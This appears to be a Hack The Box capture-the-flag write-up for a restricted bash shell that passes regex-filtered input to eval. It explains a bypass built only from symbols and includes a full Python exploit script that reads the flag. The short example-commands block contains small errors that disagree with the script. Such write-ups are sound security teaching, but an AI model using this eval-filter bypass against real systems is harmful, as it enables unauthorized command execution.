---
type: challenge
platform: Hack The Box
category: "misc"
difficulty: "medium"
status: Documents
date_started: 2026-05-11
date_completed: 2026-05-11
tags:
  - htb
  - challenge
---

# Utterly Broken Shell

## Overview

> [!note] Challenge Scenario
>
> > "This time we reduced the RegEx even more to patch all previous bypasses. Now it should be impossible to bypass, right? Right??!!"
>
> Sequel to the "Broken Shell" challenge. A remote service presents a restricted bash shell where every input line is validated against a strict regex before being passed to `eval`. The regex is even more restrictive than the predecessor — numbers, slashes, quotes, globs, and redirection are all removed.
>
> **Allowed characters regex:** `^[${}![:space:]:_=()]+$`
>
> Only these characters pass: `$`, `{`, `}`, `!`, whitespace (space/tab/newline), `:`, `_`, `=`, `(`, `)`
>
> **Compared to the predecessor "Broken Shell":**
>
> - **Removed:** `0-9` (digits), `/` (slash), `?` (glob), `"` (double quote), `&` (background), `>` (redirect)
> - **Added:** `!` (exclamation mark)
>
> The shell script source (at `/home/restricted_user/broken_shell.sh`):
>
> ```bash
> #!/bin/bash
> ALLOWED_CHARS='^[${}![:space:]:_=()]+$'
> while true; do
>     stty -echo
>     read -r command
>     stty echo
>     if [[ $command =~ $ALLOWED_CHARS ]]; then
>         eval "$command"
>     else
>         echo -e "[-] Error: Command contains disallowed characters."
>     fi
> done
> ```

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in the available material.

## Vulnerability

The critical constraint is that **no letters and no digits** are allowed in input. Yet we need to construct shell commands like `ls`, `cd`, `nl` and path arguments like `home`, `restricted_user`. The solution exploits several bash features that work entirely within the allowed character set.

### Key insight 1: Generating numbers without digits

Bash arithmetic expansion `$(())` evaluates an empty expression to `0`. The logical NOT operator `!` (now allowed!) lets us derive `1`:

- `$(())` → `0`
- `$((!$(()) ))` → `1` (logical NOT of 0)

For larger numbers, string concatenation in arithmetic context works: `$((!$(()) ))$(())` produces the string `"10"`, which bash interprets as decimal 10 when used as an offset.

### Key insight 2: Accessing `$0` without typing `0`

The variable `$0` contains the script path `/home/restricted_user/broken_shell.sh` — a goldmine of letters. But we can't type `$0` directly (digit `0` is banned). The workaround uses **indirect expansion**:

1. `__=$(())` — assigns the string `"0"` to variable `__`
2. `___=${!__}` — indirect expansion: looks up the value of `__` (which is `"0"`), then expands `$0`, yielding the full path

Important: use `__` (double underscore), not `_`, because bash auto-resets `$_` after each command.

### Key insight 3: Character extraction via parameter expansion

`${var:offset:length}` extracts a substring. Combined with our number generation:

- `${var:$((!$(()))):$((!$(())))}` — extracts 1 character at offset 1
- `${var:$((!$(())))}` — drops the first character (shift by 1)

By repeatedly shifting a cursor variable and extracting the first character, we can reach any position in the `$0` path string.

### Key insight 4: Variable names from underscores only

Since no letters or digits are allowed, all variable names must consist solely of underscores. Different counts of underscores create distinct variables:

| Variable   | Underscores | Stores                                |
| ---------- | ----------- | ------------------------------------- |
| `__`       | 2           | `"0"` (helper for indirect expansion) |
| `___`      | 3           | `$0` path string                      |
| `____`     | 4           | cursor (shifting through path)        |
| `_____`    | 5           | `'h'` (position 1)                    |
| `______`   | 6           | `'o'` (position 2)                    |
| `_______`  | 7           | `'m'` (position 3)                    |
| `________` | 8           | `'e'` (position 4)                    |
| ...        | ...         | ...                                   |

### Character map from `$0` = `/home/restricted_user/broken_shell.sh`

| Position | Character | Used for                          |
| -------- | --------- | --------------------------------- |
| 0        | `/`       | (not needed — use relative paths) |
| 1        | `h`       | `home`, `echo`                    |
| 2        | `o`       | `home`, `echo`                    |
| 3        | `m`       | `home`                            |
| 4        | `e`       | `home`, `restricted_user`, `echo` |
| 6        | `r`       | `restricted_user`                 |
| 8        | `s`       | `ls`, `restricted_user`           |
| 9        | `t`       | `restricted_user`                 |
| 11       | `i`       | `restricted_user`                 |
| 12       | `c`       | `cd`, `restricted_user`, `echo`   |
| 15       | `d`       | `cd`, `restricted_user`           |
| 16       | `_`       | `restricted_user`                 |
| 17       | `u`       | `restricted_user`                 |
| 27       | `n`       | `nl`                              |
| 32       | `l`       | `ls`, `nl`                        |

## Exploitation

The exploit sends ~40 setup commands (variable assignments and cursor shifts) followed by 6 execution commands to navigate the filesystem and read the flag.

### Exploitation sequence

1. **Setup phase** (~40 commands): assign `"0"` to `__`, get `$0` path via indirect expansion, sequentially shift through the path extracting 14 needed characters into underscore-named variables
2. `nl $___` — read the shell script source (confirms file structure)
3. `cd home` — navigate from `/` to `/home/`
4. `ls` — reveals `restricted_user` and `ubuntu` directories
5. `cd restricted_user` — navigate to user home
6. `ls` — reveals `broken_shell.sh` and `flag_you_found_it_gg`
7. `nl $(ls)` — reads all files in directory, including the flag file

### Complete exploit script

```python
#!/usr/bin/env python3
from pwn import *
import time

HOST = "154.57.164.76"
PORT = 32551

ZERO = "$(())"
ONE = "$((!$(())))"
TEN = f"{ONE}{ZERO}"
ELEVEN = f"{ONE}{ONE}"

def uvar(n):
    return "_" * n

def shift1(var):
    return f"${{{var}:{ONE}}}"

def shift_n(var, expr):
    return f"${{{var}:{expr}}}"

def first_char(var):
    return f"${{{var}:{ZERO}:{ONE}}}"

def assign(var, expr):
    return f"{var}={expr}"

def ref(var):
    return f"${var}"

V0    = uvar(2)   # "0" helper
VPATH = uvar(3)   # $0 path
VCUR  = uvar(4)   # cursor
VH = uvar(5)      # 'h' pos 1
VO = uvar(6)      # 'o' pos 2
VM = uvar(7)      # 'm' pos 3
VE = uvar(8)      # 'e' pos 4
VR = uvar(9)      # 'r' pos 6
VS = uvar(10)     # 's' pos 8
VT = uvar(11)     # 't' pos 9
VI = uvar(12)     # 'i' pos 11
VC = uvar(13)     # 'c' pos 12
VD = uvar(14)     # 'd' pos 15
VUS = uvar(15)    # '_' pos 16
VU = uvar(16)     # 'u' pos 17
VN = uvar(17)     # 'n' pos 27
VL = uvar(18)     # 'l' pos 32


cmds = []
cmds.append(assign(V0, ZERO))
cmds.append(assign(VPATH, f"${{!{V0}}}"))
cmds.append(assign(VCUR, f"${VPATH}"))

# Extract h(1), o(2), m(3), e(4)
cmds.append(assign(VCUR, shift1(VCUR))); cmds.append(assign(VH, first_char(VCUR)))
cmds.append(assign(VCUR, shift1(VCUR))); cmds.append(assign(VO, first_char(VCUR)))
cmds.append(assign(VCUR, shift1(VCUR))); cmds.append(assign(VM, first_char(VCUR)))
cmds.append(assign(VCUR, shift1(VCUR))); cmds.append(assign(VE, first_char(VCUR)))

# Extract r(6) - 2 shifts from pos 4
for _ in range(2): cmds.append(assign(VCUR, shift1(VCUR)))
cmds.append(assign(VR, first_char(VCUR)))


# Extract s(8) - 2 shifts from pos 6
for _ in range(2): cmds.append(assign(VCUR, shift1(VCUR)))
cmds.append(assign(VS, first_char(VCUR)))

# Extract t(9) - 1 shift
cmds.append(assign(VCUR, shift1(VCUR))); cmds.append(assign(VT, first_char(VCUR)))

# Extract i(11) - 2 shifts
for _ in range(2): cmds.append(assign(VCUR, shift1(VCUR)))
cmds.append(assign(VI, first_char(VCUR)))

# Extract c(12) - 1 shift
cmds.append(assign(VCUR, shift1(VCUR))); cmds.append(assign(VC, first_char(VCUR)))

# Extract d(15) - 3 shifts
for _ in range(3): cmds.append(assign(VCUR, shift1(VCUR)))
cmds.append(assign(VD, first_char(VCUR)))


# Extract _(16), u(17) - 1 shift each
cmds.append(assign(VCUR, shift1(VCUR))); cmds.append(assign(VUS, first_char(VCUR)))
cmds.append(assign(VCUR, shift1(VCUR))); cmds.append(assign(VU, first_char(VCUR)))

# Extract n(27) - shift by 10 from pos 17
cmds.append(assign(VCUR, shift_n(VCUR, TEN))); cmds.append(assign(VN, first_char(VCUR)))

# Extract l(32) - 5 shifts from pos 27
for _ in range(5): cmds.append(assign(VCUR, shift1(VCUR)))
cmds.append(assign(VL, first_char(VCUR)))

def build_str(vars_list):
    return "".join(f"${v}" for v in vars_list)


CD = build_str([VC, VD])
LS = build_str([VL, VS])
NL = build_str([VN, VL])
HOME = build_str([VH, VO, VM, VE])
RESTR_USER = build_str([VR, VE, VS, VT, VR, VI, VC, VT, VE, VD, VUS, VU, VS, VE, VR])

cmds.append(f"{NL} ${VPATH}")         # nl script source
cmds.append(f"{CD} {HOME}")           # cd home
cmds.append(LS)                        # ls /home/
cmds.append(f"{CD} {RESTR_USER}")     # cd restricted_user
cmds.append(LS)                        # ls user home
cmds.append(f"{NL} $({LS})")          # nl $(ls) - read flag


r = remote(HOST, PORT)
r.recv(timeout=5)

for cmd in cmds[:-6]:
    r.sendline(cmd.encode())
    time.sleep(0.1)

time.sleep(1.5)
try: r.recv(timeout=2)
except: pass

for cmd in cmds[-6:]:
    r.sendline(cmd.encode())
    time.sleep(1.5)
    data = r.recv(timeout=2).decode(errors='replace')
    print(data)

r.close()
```

### Example of generated commands (first few)

Every command passes the regex `^[${}![:space:]:_=()]+$`:

```
__=$(())                                          # __ = "0"
___=${!__}                                        # ___ = $0 = "/home/restricted_user/broken_shell.sh"
____=$___                                         # ____ = cursor copy
____=${____:$((!$(()))):}                          # shift cursor by 1
_____=${____:$(())::$((!$(())))}                   # _____ = 'h'
...
$__________________$__________  $($__________________$__________)   # nl $(ls)
```

## Flag

`HTB{...}`
